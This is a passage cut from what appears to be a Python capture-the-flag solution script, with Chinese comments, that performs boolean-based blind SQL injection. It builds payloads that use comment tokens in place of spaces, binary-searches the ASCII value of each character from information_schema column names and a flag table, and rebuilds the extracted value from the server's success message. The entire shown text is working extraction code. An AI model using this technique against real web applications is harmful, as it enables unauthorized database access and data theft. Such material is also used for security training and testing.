            # 爆字段名 payload = url + "(ascii(substr((select/**/group_concat(column_name)/**/from/**/information_schema.columns/**/where/**/table_name='flag'),%d,1))>%d)" % (i,mid)
            # 爆数据 payload = url + "(ascii(substr((select/**/value/**/from/**/ctf.flag),%d,1))>%d)" % (i,mid)
            res=requests.get(payload)
            if (suscess_message in res.text):
                left=mid+1
            else :
                right=mid
            mid =(left+right)//2
            # time.sleep(0.2) 题目有速度限制，爆字段再开这个
        value+=chr(mid)
        print(value)

if __name__=="__main__":
    blindsql()
```
